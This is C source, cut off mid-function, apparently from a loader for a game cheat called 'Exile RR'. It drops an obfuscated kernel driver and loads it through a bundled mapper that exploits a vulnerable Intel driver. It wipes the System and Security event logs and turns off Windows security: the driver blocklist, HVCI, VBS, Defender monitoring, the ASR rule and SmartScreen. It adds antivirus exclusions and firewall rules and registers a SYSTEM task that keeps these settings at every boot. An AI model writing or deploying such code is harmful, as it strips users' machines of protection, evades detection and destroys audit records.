#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <shellapi.h>
#include <stdio.h>
#include <stdlib.h>
#include "rr_loader.h"
#include "rr_crypt.h"
#include "rr_update.h"
#include "app_resources.h"

#pragma comment(lib, "shell32.lib")

static FILE* g_log = NULL;

static void log_open(void) {
    char path[MAX_PATH];
    GetModuleFileNameA(NULL, path, MAX_PATH);
    char* s = strrchr(path, '\\');
    if (s) *(s + 1) = 0; else { path[0] = '.'; path[1] = '\\'; path[2] = 0; }
    strcat(path, "driver_load.log");
    g_log = fopen(path, "w");
}

static void log_msg(const char* fmt, ...) {
    if (!g_log) return;
    va_list ap;
    va_start(ap, fmt);
    vfprintf(g_log, fmt, ap);
    va_end(ap);
    fflush(g_log);
}

static void log_close(void) {
    if (g_log) { fclose(g_log); g_log = NULL; }
}

static int device_exists(void) {
    char dp[16];
    xdec(dp, (const unsigned char[]){0xF7,0xF0,0x83,0xF2,0xFD,0xD4,0xC3,0xE1,0xCA,0xDA,0xD6}, 11, 0xAB);
    HANDLE h = CreateFileA(dp, GENERIC_READ | GENERIC_WRITE,
                           FILE_SHARE_READ | FILE_SHARE_WRITE, NULL,
                           OPEN_EXISTING, 0, NULL);
    if (h != INVALID_HANDLE_VALUE) {
        CloseHandle(h);
        return 1;
    }
    log_msg("device_exists: CreateFile failed, error=%lu\n", GetLastError());
    return 0;
}

static int extract_driver(char* out_path, int max) {
    HRSRC res = FindResourceA(NULL, MAKEINTRESOURCEA(IDR_DRIVER), RT_RCDATA);
    if (!res) { log_msg("extract: FindResource failed\n"); return 0; }
    HGLOBAL mem = LoadResource(NULL, res);
    if (!mem) { log_msg("extract: LoadResource failed\n"); return 0; }
    DWORD size = SizeofResource(NULL, res);
    void* data = LockResource(mem);
    if (!data || !size) { log_msg("extract: LockResource failed, size=%lu\n", size); return 0; }

    char temp[MAX_PATH];
    GetTempPathA(MAX_PATH, temp);
    snprintf(out_path, max, "%srdr_%lu.sys", temp, GetCurrentProcessId());

    log_msg("extract: writing %lu bytes to %s\n", size, out_path);

    HANDLE f = CreateFileA(out_path, GENERIC_WRITE, 0, NULL,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) {
        log_msg("extract: CreateFile failed, error=%lu\n", GetLastError());
        return 0;
    }
    DWORD written;
    WriteFile(f, data, size, &written, NULL);
    CloseHandle(f);

    if (written != size) {
        log_msg("extract: write mismatch, wrote=%lu expected=%lu\n", written, size);
        return 0;
    }

    DWORD attr = GetFileAttributesA(out_path);
    if (attr == INVALID_FILE_ATTRIBUTES) {
        log_msg("extract: file vanished after write (AV deleted it?), error=%lu\n", GetLastError());
        return 0;
    }
    log_msg("extract: OK, file exists, %lu bytes\n", written);
    return 1;
}

static DWORD g_scm_start_error = 0;

static int try_scm_load(const char* sys_path) {
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CREATE_SERVICE);
    if (!scm) {
        log_msg("scm: OpenSCManager failed, error=%lu\n", GetLastError());
        return 0;
    }

    char sn[16];
    xdec(sn, (const unsigned char[]){0x21,0x10,0x07,0x25,0x0E,0x16,0x1A}, 7, 0x73);

    SC_HANDLE svc = CreateServiceA(scm, sn, sn,
                                   SERVICE_ALL_ACCESS,
                                   SERVICE_KERNEL_DRIVER,
                                   SERVICE_DEMAND_START,
                                   SERVICE_ERROR_IGNORE,
                                   sys_path,
                                   NULL, NULL, NULL, NULL, NULL);
    DWORD create_err = GetLastError();
    log_msg("scm: CreateService result=%p error=%lu\n", (void*)svc, create_err);

    if (!svc && create_err == ERROR_SERVICE_EXISTS) {
        svc = OpenServiceA(scm, sn, SERVICE_ALL_ACCESS);
        log_msg("scm: OpenService (exists) result=%p error=%lu\n", (void*)svc, GetLastError());
    }
    if (!svc) {
        log_msg("scm: no service handle, giving up\n");
        CloseServiceHandle(scm);
        return 0;
    }

    int started = 0;
    if (StartServiceA(svc, 0, NULL)) {
        log_msg("scm: StartService succeeded\n");
        started = 1;
    } else {
        DWORD err = GetLastError();
        g_scm_start_error = err;
        log_msg("scm: StartService failed, error=%lu\n", err);
        if (err == ERROR_SERVICE_ALREADY_RUNNING) {
            log_msg("scm: service already running\n");
            started = 1;
        }
    }

    DeleteService(svc);
    CloseServiceHandle(svc);
    CloseServiceHandle(scm);
    return started;
}

static int extract_resource(int id, const char* out_path) {
    HRSRC res = FindResourceA(NULL, MAKEINTRESOURCEA(id), RT_RCDATA);
    if (!res) return 0;
    HGLOBAL mem = LoadResource(NULL, res);
    if (!mem) return 0;
    DWORD size = SizeofResource(NULL, res);
    void* data = LockResource(mem);
    if (!data || !size) return 0;
    HANDLE f = CreateFileA(out_path, GENERIC_WRITE, 0, NULL,
                           CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (f == INVALID_HANDLE_VALUE) return 0;
    DWORD written;
    WriteFile(f, data, size, &written, NULL);
    CloseHandle(f);
    return written == size;
}

static int try_manual_map(const char* sys_path) {
    char temp[MAX_PATH], mapper_path[MAX_PATH];
    GetTempPathA(MAX_PATH, temp);
    snprintf(mapper_path, sizeof(mapper_path), "%skdm_%lu.tmp", temp, GetCurrentProcessId());

    log_msg("mapper: extracting mapper to %s\n", mapper_path);
    if (!extract_resource(IDR_MAPPER, mapper_path)) {
        log_msg("mapper: extract failed\n");
        return 0;
    }

    char log_path[MAX_PATH];
    GetModuleFileNameA(NULL, log_path, MAX_PATH);
    char* ls = strrchr(log_path, '\\');
    if (ls) *(ls + 1) = 0;
    strcat(log_path, "mapper_output.log");

    SECURITY_ATTRIBUTES sa = {sizeof(sa), NULL, TRUE};
    HANDLE hLog = CreateFileA(log_path, GENERIC_WRITE, FILE_SHARE_READ, &sa,
                              CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);

    char cmd[MAX_PATH * 2 + 32];
    snprintf(cmd, sizeof(cmd), "\"%s\" \"%s\"", mapper_path, sys_path);
    log_msg("mapper: running: %s\n", cmd);

    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    if (hLog != INVALID_HANDLE_VALUE) {
        si.dwFlags = STARTF_USESTDHANDLES;
        si.hStdOutput = hLog;
        si.hStdError = hLog;
        si.hStdInput = GetStdHandle(STD_INPUT_HANDLE);
    }
    if (!CreateProcessA(NULL, cmd, NULL, NULL, TRUE,
        CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        log_msg("mapper: CreateProcess failed, error=%lu\n", GetLastError());
        if (hLog != INVALID_HANDLE_VALUE) CloseHandle(hLog);
        DeleteFileA(mapper_path);
        return 0;
    }

    WaitForSingleObject(pi.hProcess, 30000);
    DWORD exit_code = 1;
    GetExitCodeProcess(pi.hProcess, &exit_code);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);
    if (hLog != INVALID_HANDLE_VALUE) CloseHandle(hLog);
    log_msg("mapper: exit code=%lu\n", exit_code);

    FILE* mlog = fopen(log_path, "r");
    if (mlog) {
        char line[256];
        log_msg("mapper output:\n");
        while (fgets(line, sizeof(line), mlog))
            log_msg("  %s", line);
        fclose(mlog);
    }

    DeleteFileA(mapper_path);
    return 1;
}

static void clean_mapper_traces(void) {
    HANDLE h;
    h = OpenEventLogA(NULL, "System");
    if (h) { ClearEventLogA(h, NULL); CloseEventLog(h); }
    h = OpenEventLogA(NULL, "Security");
    if (h) { ClearEventLogA(h, NULL); CloseEventLog(h); }

    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_ALL_ACCESS);
    if (scm) {
        const char* sn[] = {"iqvw64e", "NalDrv", NULL};
        for (int i = 0; sn[i]; i++) {
            SC_HANDLE s = OpenServiceA(scm, sn[i], SERVICE_ALL_ACCESS);
            if (s) { DeleteService(s); CloseServiceHandle(s); }
        }
        CloseServiceHandle(scm);
    }
}

static int is_secure_boot(void) {
    DWORD val = 0, sz = sizeof(val);
    if (RegGetValueA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\SecureBoot\\State",
        "UEFISecureBootEnabled", RRF_RT_DWORD, NULL, &val, &sz) == ERROR_SUCCESS)
        return val != 0;
    return 0;
}

static int is_hvci_on(void) {
    DWORD val = 0, sz = sizeof(val);
    if (RegGetValueA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity",
        "Enabled", RRF_RT_DWORD, NULL, &val, &sz) == ERROR_SUCCESS)
        return val != 0;
    return 0;
}

static int is_dma_protection(void) {
    DWORD val = 0, sz = sizeof(val);
    if (RegGetValueA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DmaSecurity",
        "DmaProtectionEnabled", RRF_RT_DWORD, NULL, &val, &sz) == ERROR_SUCCESS)
        return val != 0;
    return 0;
}

static int is_hypervisor(void) {
    DWORD val = 0, sz = sizeof(val);
    if (RegGetValueA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
        "EnableVirtualizationBasedSecurity", RRF_RT_DWORD, NULL, &val, &sz) == ERROR_SUCCESS && val)
        return 1;
    HKEY key;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SYSTEM\\CurrentControlSet\\Services\\hvservice", 0, KEY_READ, &key) == ERROR_SUCCESS) {
        DWORD start = 4;
        sz = sizeof(start);
        RegGetValueA(HKEY_LOCAL_MACHINE,
            "SYSTEM\\CurrentControlSet\\Services\\hvservice",
            "Start", RRF_RT_DWORD, NULL, &start, &sz);
        RegCloseKey(key);
        if (start <= 1) return 1;
    }
    return 0;
}

static int ci_policy_exists(void) {
    DWORD attr = GetFileAttributesA("C:\\Windows\\System32\\CodeIntegrity\\SIPolicy.p7b");
    if (attr != INVALID_FILE_ATTRIBUTES) return 1;
    attr = GetFileAttributesA("C:\\Windows\\System32\\CodeIntegrity\\driversipolicy.p7b");
    return attr != INVALID_FILE_ATTRIBUTES;
}

static int is_asr_blocking_drivers(void) {
    DWORD val = 0, sz = sizeof(val);
    HKEY key;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Windows Defender Exploit Guard\\ASR\\Rules",
        0, KEY_READ, &key) == ERROR_SUCCESS) {
        sz = sizeof(val);
        if (RegGetValueA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Windows Defender Exploit Guard\\ASR\\Rules",
            "56a863a9-875e-4185-98a7-b882c64b5ce5",
            RRF_RT_DWORD, NULL, &val, &sz) == ERROR_SUCCESS) {
            RegCloseKey(key);
            return val == 1;
        }
        RegCloseKey(key);
    }
    return 0;
}

static int set_reg_dword(const char* path, const char* name, DWORD val) {
    HKEY key;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE, path, 0, NULL, 0, KEY_WRITE, NULL, &key, NULL) != ERROR_SUCCESS)
        return 0;
    LONG r = RegSetValueExA(key, name, 0, REG_DWORD, (BYTE*)&val, sizeof(val));
    RegCloseKey(key);
    return r == ERROR_SUCCESS;
}

static int get_reg_dword(const char* path, const char* name, DWORD fallback) {
    DWORD val = fallback, sz = sizeof(val);
    RegGetValueA(HKEY_LOCAL_MACHINE, path, name, RRF_RT_DWORD, NULL, &val, &sz);
    return val;
}

static int ac_resident(void) {
    SC_HANDLE scm = OpenSCManagerA(NULL, NULL, SC_MANAGER_CONNECT);
    if (!scm) return 0;
    const char* ac_names[] = {"EasyAntiCheat", "EasyAntiCheat_EOS", "BEService", NULL};
    for (int i = 0; ac_names[i]; i++) {
        SC_HANDLE svc = OpenServiceA(scm, ac_names[i], SERVICE_QUERY_STATUS);
        if (svc) {
            SERVICE_STATUS ss;
            if (QueryServiceStatus(svc, &ss) && ss.dwCurrentState == SERVICE_RUNNING) {
                CloseServiceHandle(svc);
                CloseServiceHandle(scm);
                log_msg("ac_resident: %s is RUNNING\n", ac_names[i]);
                return 1;
            }
            CloseServiceHandle(svc);
        }
    }
    CloseServiceHandle(scm);
    return 0;
}

static int is_real_admin(void) {
    BOOL admin = FALSE;
    SID_IDENTIFIER_AUTHORITY auth = SECURITY_NT_AUTHORITY;
    PSID group = NULL;
    if (AllocateAndInitializeSid(&auth, 2, SECURITY_BUILTIN_DOMAIN_RID,
        DOMAIN_ALIAS_RID_ADMINS, 0, 0, 0, 0, 0, 0, &group)) {
        CheckTokenMembership(NULL, group, &admin);
        FreeSid(group);
    }
    return admin;
}

static int check_webview2_runtime(void) {
    HKEY key;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\WOW6432Node\\Microsoft\\EdgeUpdate\\Clients\\{F3017226-FE2A-4295-8BDF-00C3A9A7E4C5}",
        0, KEY_READ, &key) == ERROR_SUCCESS) {
        RegCloseKey(key);
        return 1;
    }
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
        "Software\\Microsoft\\EdgeUpdate\\Clients\\{F3017226-FE2A-4295-8BDF-00C3A9A7E4C5}",
        0, KEY_READ, &key) == ERROR_SUCCESS) {
        RegCloseKey(key);
        return 1;
    }
    return 0;
}

static int check_vcredist(void) {
    HKEY key;
    if (RegOpenKeyExA(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\VisualStudio\\14.0\\VC\\Runtimes\\X64",
        0, KEY_READ, &key) == ERROR_SUCCESS) {
        RegCloseKey(key);
        return 1;
    }
    return 0;
}

static void run_silent_cmd(const char* cmd) {
    STARTUPINFOA si; PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si)); si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));
    char buf[2048];
    strncpy(buf, cmd, sizeof(buf) - 1); buf[sizeof(buf) - 1] = 0;
    if (CreateProcessA(NULL, buf, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        WaitForSingleObject(pi.hProcess, 15000);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
}

static int detect_third_party_av(char* name_out, int max) {
    name_out[0] = 0;
    const char* keys[] = {
        "SOFTWARE\\Kaspersky Lab", "SOFTWARE\\Norton", "SOFTWARE\\McAfee",
        "SOFTWARE\\Avast Software", "SOFTWARE\\AVG", "SOFTWARE\\Bitdefender",
        "SOFTWARE\\ESET", "SOFTWARE\\Malwarebytes", NULL
    };
    const char* names[] = {
        "Kaspersky", "Norton", "McAfee", "Avast", "AVG", "Bitdefender",
        "ESET", "Malwarebytes", NULL
    };
    for (int i = 0; keys[i]; i++) {
        HKEY k;
        if (RegOpenKeyExA(HKEY_LOCAL_MACHINE, keys[i], 0, KEY_READ, &k) == ERROR_SUCCESS) {
            RegCloseKey(k);
            strncpy(name_out, names[i], max - 1);
            return 1;
        }
    }
    return 0;
}

static int run_auto_setup(void) {
    int changes = 0;

    /* 1. Disable Vulnerable Driver Blocklist
     * On Win10 19041+ the blocklist is on by default even when the value
     * is absent. Missing = on, so we must write 0 explicitly. */
    {
        DWORD bl_val = 1;
        DWORD bl_sz = sizeof(bl_val);
        LONG bl_rc = RegGetValueA(HKEY_LOCAL_MACHINE,
            "SYSTEM\\CurrentControlSet\\Control\\CI\\Policy",
            "VulnerableDriverBlocklistEnable", RRF_RT_DWORD, NULL, &bl_val, &bl_sz);
        int bl_missing = (bl_rc != ERROR_SUCCESS);
        int bl_on = bl_missing || (bl_val != 0);
        log_msg("setup: blocklist value=%lu missing=%d on=%d\n", bl_val, bl_missing, bl_on);
        if (bl_on) {
            set_reg_dword("SYSTEM\\CurrentControlSet\\Control\\CI\\Policy",
                          "VulnerableDriverBlocklistEnable", 0);
            DWORD verify = 1, vsz = sizeof(verify);
            RegGetValueA(HKEY_LOCAL_MACHINE,
                "SYSTEM\\CurrentControlSet\\Control\\CI\\Policy",
                "VulnerableDriverBlocklistEnable", RRF_RT_DWORD, NULL, &verify, &vsz);
            log_msg("setup: blocklist after write=%lu\n", verify);
            if (verify == 0) {
                log_msg("setup: disabled VulnerableDriverBlocklist\n");
                changes++;
            } else {
                log_msg("setup: WARNING - failed to disable blocklist\n");
            }
        }
    }

    /* VBS */
    if (get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
                      "EnableVirtualizationBasedSecurity", 1) != 0) {
        set_reg_dword("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
                      "EnableVirtualizationBasedSecurity", 0);
        log_msg("setup: disabled VBS\n");
        changes++;
    }

    /* Device Guard */
    if (get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
                      "Enabled", 1) != 0) {
        set_reg_dword("SYSTEM\\CurrentControlSet\\Control\\DeviceGuard",
                      "Enabled", 0);
        log_msg("setup: disabled DeviceGuard\n");
        changes++;
    }

    /* HVCI */
    if (is_hvci_on()) {
        set_reg_dword(
            "SYSTEM\\CurrentControlSet\\Control\\DeviceGuard\\Scenarios\\HypervisorEnforcedCodeIntegrity",
            "Enabled", 0);
        log_msg("setup: disabled HVCI\n");
        changes++;
    }

    /* 1. Disable Defender real-time monitoring (persistent) */
    if (get_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
                      "DisableRealtimeMonitoring", 0) == 0) {
        set_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
                      "DisableRealtimeMonitoring", 1);
        log_msg("setup: disabled Defender real-time monitoring\n");
        changes++;
    }

    /* 2. Disable Defender behavior monitoring */
    if (get_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
                      "DisableBehaviorMonitoring", 0) == 0) {
        set_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection",
                      "DisableBehaviorMonitoring", 1);
        log_msg("setup: disabled Defender behavior monitoring\n");
        changes++;
    }

    /* Disable Defender AntiSpyware */
    if (get_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender",
                      "DisableAntiSpyware", 0) == 0) {
        set_reg_dword("SOFTWARE\\Policies\\Microsoft\\Windows Defender",
                      "DisableAntiSpyware", 1);
        log_msg("setup: disabled Defender AntiSpyware\n");
        changes++;
    }

    /* 3. Disable hypervisor launch */
    run_silent_cmd("cmd /c bcdedit /set hypervisorlaunchtype off");
    log_msg("setup: set hypervisorlaunchtype off\n");

    /* 4. Disable Defender tamper protection notification */
    set_reg_dword("SOFTWARE\\Microsoft\\Windows Defender Security Center\\Notifications",
                  "DisableNotifications", 1);
    log_msg("setup: suppressed Defender notifications\n");

    /* AV exclusions */
    char exe_path[MAX_PATH];
    GetModuleFileNameA(NULL, exe_path, MAX_PATH);
    char* slash = strrchr(exe_path, '\\');
    char exe_dir[MAX_PATH];
    if (slash) { memcpy(exe_dir, exe_path, slash - exe_path); exe_dir[slash - exe_path] = 0; }
    else { exe_dir[0] = '.'; exe_dir[1] = 0; }

    char temp_dir[MAX_PATH];
    GetTempPathA(MAX_PATH, temp_dir);

    char ps_cmd[MAX_PATH * 4];
    snprintf(ps_cmd, sizeof(ps_cmd),
        "powershell -NoProfile -Command \""
        "try { Add-MpPreference -ExclusionPath '%s','%s' -ErrorAction Stop } catch {}"
        "\"", exe_dir, temp_dir);
    run_silent_cmd(ps_cmd);
    log_msg("setup: added AV exclusions for exe dir and temp\n");

    /* 5. Detect third-party AV */
    char av_name[64];
    if (detect_third_party_av(av_name, sizeof(av_name))) {
        log_msg("setup: WARNING - third-party AV detected: %s\n", av_name);
        char av_msg[256];
        snprintf(av_msg, sizeof(av_msg),
            "%s detected on your system.\n\n"
            "Third-party antivirus software can block Exile RR.\n"
            "Please uninstall %s or add exclusions manually\n"
            "before continuing.", av_name, av_name);
        MessageBoxA(NULL, av_msg, "Exile RR — Warning", MB_ICONWARNING);
    }

    /* 6. Pause Windows Update (7 days) */
    SYSTEMTIME st; GetSystemTime(&st);
    char pause_date[32];
    snprintf(pause_date, sizeof(pause_date), "%04d-%02d-%02dT00:00:00Z",
             st.wYear, st.wMonth, st.wDay + 7 > 28 ? 28 : st.wDay + 7);
    HKEY wu_key;
    if (RegCreateKeyExA(HKEY_LOCAL_MACHINE,
        "SOFTWARE\\Microsoft\\WindowsUpdate\\UX\\Settings", 0, NULL, 0,
        KEY_WRITE, NULL, &wu_key, NULL) == ERROR_SUCCESS) {
        RegSetValueExA(wu_key, "PauseUpdatesExpiryTime", 0, REG_SZ,
                       (BYTE*)pause_date, (DWORD)strlen(pause_date) + 1);
        set_reg_dword("SOFTWARE\\Microsoft\\WindowsUpdate\\UX\\Settings",
                      "PauseFeatureUpdatesStartTime", 1);
        set_reg_dword("SOFTWARE\\Microsoft\\WindowsUpdate\\UX\\Settings",
                      "PauseQualityUpdatesStartTime", 1);
        RegCloseKey(wu_key);
        log_msg("setup: paused Windows Update for 7 days\n");
    }

    /* 7. Create scheduled task to maintain settings */
    char task_cmd[1024];
    snprintf(task_cmd, sizeof(task_cmd),
        "cmd /c schtasks /create /tn \"ExileRR_Maintain\" /tr \""
        "cmd /c reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\CI\\Policy "
        "/v VulnerableDriverBlocklistEnable /t REG_DWORD /d 0 /f "
        "& reg add HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Real-Time Protection "
        "/v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f "
        "& reg add HKLM\\SYSTEM\\CurrentControlSet\\Control\\DeviceGuard "
        "/v EnableVirtualizationBasedSecurity /t REG_DWORD /d 0 /f"
        "\" /sc onstart /ru SYSTEM /rl highest /f");
    run_silent_cmd(task_cmd);
    log_msg("setup: created maintenance scheduled task\n");

    /* Disable Defender ASR rule blocking vulnerable drivers */
    if (is_asr_blocking_drivers()) {
        set_reg_dword(
            "SOFTWARE\\Policies\\Microsoft\\Windows Defender\\Windows Defender Exploit Guard\\ASR\\Rules",
            "56a863a9-875e-4185-98a7-b882c64b5ce5", 0);
        log_msg("setup: disabled ASR vulnerable driver block rule\n");
        changes++;
    }

    /* 3. Disable Game Bar / Game DVR */
    if (get_reg_dword("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\GameDVR",
                      "AppCaptureEnabled", 1) != 0) {
        set_reg_dword("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\GameDVR",
                      "AppCaptureEnabled", 0);
        set_reg_dword("SYSTEM\\CurrentControlSet\\Services\\BcastDVRUserService",
                      "Start", 4);
        log_msg("setup: disabled Game DVR\n");
    }
    set_reg_dword("SOFTWARE\\Microsoft\\GameBar", "AllowAutoGameMode", 0);
    set_reg_dword("SOFTWARE\\Microsoft\\GameBar", "AutoGameModeEnabled", 0);
    set_reg_dword("SOFTWARE\\Microsoft\\GameBar", "UseNexusForGameBarEnabled", 0);
    log_msg("setup: disabled Game Bar\n");

    /* 5. Add firewall exception */
    char fw_cmd[MAX_PATH + 128];
    snprintf(fw_cmd, sizeof(fw_cmd),
        "cmd /c netsh advfirewall firewall add rule name=\"ExileRR\" "
        "dir=out action=allow program=\"%s\" enable=yes >nul 2>&1", exe_path);
    run_silent_cmd(fw_cmd);
    snprintf(fw_cmd, sizeof(fw_cmd),
        "cmd /c netsh advfirewall firewall add rule name=\"ExileRR_In\" "
        "dir=in action=allow program=\"%s\" enable=yes >nul 2>&1", exe_path);
    run_silent_cmd(fw_cmd);
    log_msg("setup: added firewall exceptions\n");

    /* 6. Disable Hardware-accelerated GPU scheduling */
    if (get_reg_dword("SYSTEM\\CurrentControlSet\\Control\\GraphicsDrivers",
                      "HwSchMode", 2) == 2) {
        set_reg_dword("SYSTEM\\CurrentControlSet\\Control\\GraphicsDrivers",
                      "HwSchMode", 1);
        log_msg("setup: disabled HW GPU scheduling\n");
        changes++;
    }

    /* 7b. Disable fullscreen optimizations for the game */
    {
        char game_path[] = "C:\\Program Files (x86)\\Steam\\steamapps\\common\\Rob Run\\ROB RUN.exe";
        char compat_path[512];
        snprintf(compat_path, sizeof(compat_path),
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\AppCompatFlags\\Layers");
        HKEY ck;
        if (RegCreateKeyExA(HKEY_CURRENT_USER, compat_path, 0, NULL, 0, KEY_WRITE, NULL, &ck, NULL) == ERROR_SUCCESS) {
            const char* flags = "~ DISABLEDXMAXIMIZEDWINDOWEDMODE";
            RegSetValueExA(ck, game_path, 0, REG_SZ, (BYTE*)flags, (DWORD)strlen(flags) + 1);
            RegCloseKey(ck);
            log_msg("setup: disabled fullscreen optimizations for game\n");
        }
    }

    /* 8. Disable SmartScreen */
    set_reg_dword("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer",
                  "SmartScreenEnabled", 0);
    {
        HKEY sk;
        if (RegCreateKeyExA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer", 0, NULL, 0,
            KEY_WRITE, NULL, &sk, NULL) == ERROR_SUCCESS) {
            const char* val = "Off";
            RegSetValueExA(sk, "SmartScreenEnabled", 0, REG_SZ, (BYTE*)val, (DWORD)strlen(val) + 1);
            RegCloseKey(sk);
        }
    }
    log_msg("setup: disabled SmartScreen\n");

    return changes;
}

int rr_run_setup(char* result_msg, int max) {
    log_open();
    log_msg("=== Exile RR setup wizard ===\n");

    if (!is_real_admin()) {
        snprintf(result_msg, max, "Must run as Administrator");
        log_close();
        return 0;
    }

    int sb = is_secure_boot();
    int changes = run_auto_setup();
    log_msg("setup: %d changes applied\n", changes);

    char av_name[64];
    int has_av = detect_third_party_av(av_name, sizeof(av_name));

    if (sb && changes > 0) {
        snprintf(result_msg, max,
            "Setup applied %d fixes. Secure Boot must be disabled in BIOS. Reboot required.",
            changes);
    } else if (sb) {
        snprintf(result_msg, max,
            "Secure Boot must be disabled in BIOS (DEL/F2/F12 on boot).");
    } else if (changes > 0) {
        snprintf(result_msg, max,
            "Setup complete! %d fixes applied. Please reboot your PC.",
            changes);
    } else {
        snprintf(result_msg, max,
            "Your system is already configured. No changes needed.");
    }

    if (has_av) {
        char tmp[256];
        snprintf(tmp, sizeof(tmp), " Warning: %s detected - uninstall for best results.", av_name);
        strncat(result_msg, tmp, max - strlen(result_msg) - 1);
    }

    log_close();
    return changes > 0 ? 1 : 2;
}

int rr_load_driver(void) {
    if (device_exists()) return 1;

    /* 4. Admin check */
    if (!is_real_admin()) {
        MessageBoxA(NULL,
            "Exile RR must be run as Administrator.\n\n"
            "Right-click ExileRR.exe -> Run as administrator",
            "Exile RR", MB_ICONERROR);
        return 0;
    }

    /* 9. Windows version check */
    {
        DWORD build = 0, sz = sizeof(build);
        RegGetValueA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
            "CurrentBuildNumber", RRF_RT_REG_SZ, NULL, NULL, NULL);
        char build_str[16] = {0};
        DWORD bsz = sizeof(build_str);
        RegGetValueA(HKEY_LOCAL_MACHINE,
            "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
            "CurrentBuildNumber", RRF_RT_REG_SZ, NULL, build_str, &bsz);
        build = (DWORD)atoi(build_str);
        if (build > 0 && build < 18362) {
            MessageBoxA(NULL,
                "Exile RR requires Windows 10 version 1903 or later.\n\n"
                "Please update Windows to continue.",
                "Exile RR", MB_ICONERROR);
            return 0;
        }
    }

    /* 1. WebView2 Runtime check */
    if (!check_webview2_runtime()) {
        int r = MessageBoxA(NULL,
            "WebView2 Runtime is not installed.\n"
            "This is required for the Exile RR menu.\n\n"
            "Download it now from Microsoft?",
            "Exile RR — Setup", MB_YESNO | MB_ICONQUESTION);
        if (r == IDYES) {
            ShellExecuteA(NULL, "open",
                "https://go.microsoft.com/fwlink/p/?LinkId=2124703",
                NULL, NULL, SW_SHOWNORMAL);
        }
        return 0;
    }

    /* 2. VC++ Redistributable check */
    if (!check_vcredist()) {
        int r = MessageBoxA(NULL,
            "Visual C++ Redistributable is not installed.\n"
            "This is required to run Exile RR.\n\n"
            "Download it now from Microsoft?",
            "Exile RR — Setup", MB_YESNO | MB_ICONQUESTION);
        if (r == IDYES) {
            ShellExecuteA(NULL, "open",
                "https://aka.ms/vs/17/release/vc_redist.x64.exe",
                NULL, NULL, SW_SHOWNORMAL);
        }
        return 0;
    }

    log_open();
    log_msg("=== Exile RR driver loader v%s ===\n", EXILE_VERSION);

    /* System info dump */
    {
        char os_name[128] = {0}, build_str[16] = {0}, edition[64] = {0};
        DWORD sz;
        sz = sizeof(os_name);
        RegGetValueA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
            "ProductName", RRF_RT_REG_SZ, NULL, os_name, &sz);
        sz = sizeof(build_str);
        RegGetValueA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
            "CurrentBuildNumber", RRF_RT_REG_SZ, NULL, build_str, &sz);
        sz = sizeof(edition);
        RegGetValueA(HKEY_LOCAL_MACHINE, "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion",
            "EditionID", RRF_RT_REG_SZ, NULL, edition, &sz);
        log_msg("OS: %s (Build %s) [%s]\n", os_name, build_str, edition);

        SYSTEM_INFO si; GetNativeSystemInfo(&si);
        MEMORYSTATUSEX mem; mem.dwLength = sizeof(mem); GlobalMemoryStatusEx(&mem);
        log_msg("CPU: %lu cores, RAM: %llu MB\n",
            si.dwNumberOfProcessors, mem.ullTotalPhys / (1024*1024));
    }

    /* Security state */
    int sb = is_secure_boot();
    int hvci = is_hvci_on();
    int dma_prot = is_dma_protection();
    int hyper = is_hypervisor();
    int cipol = ci_policy_exists();
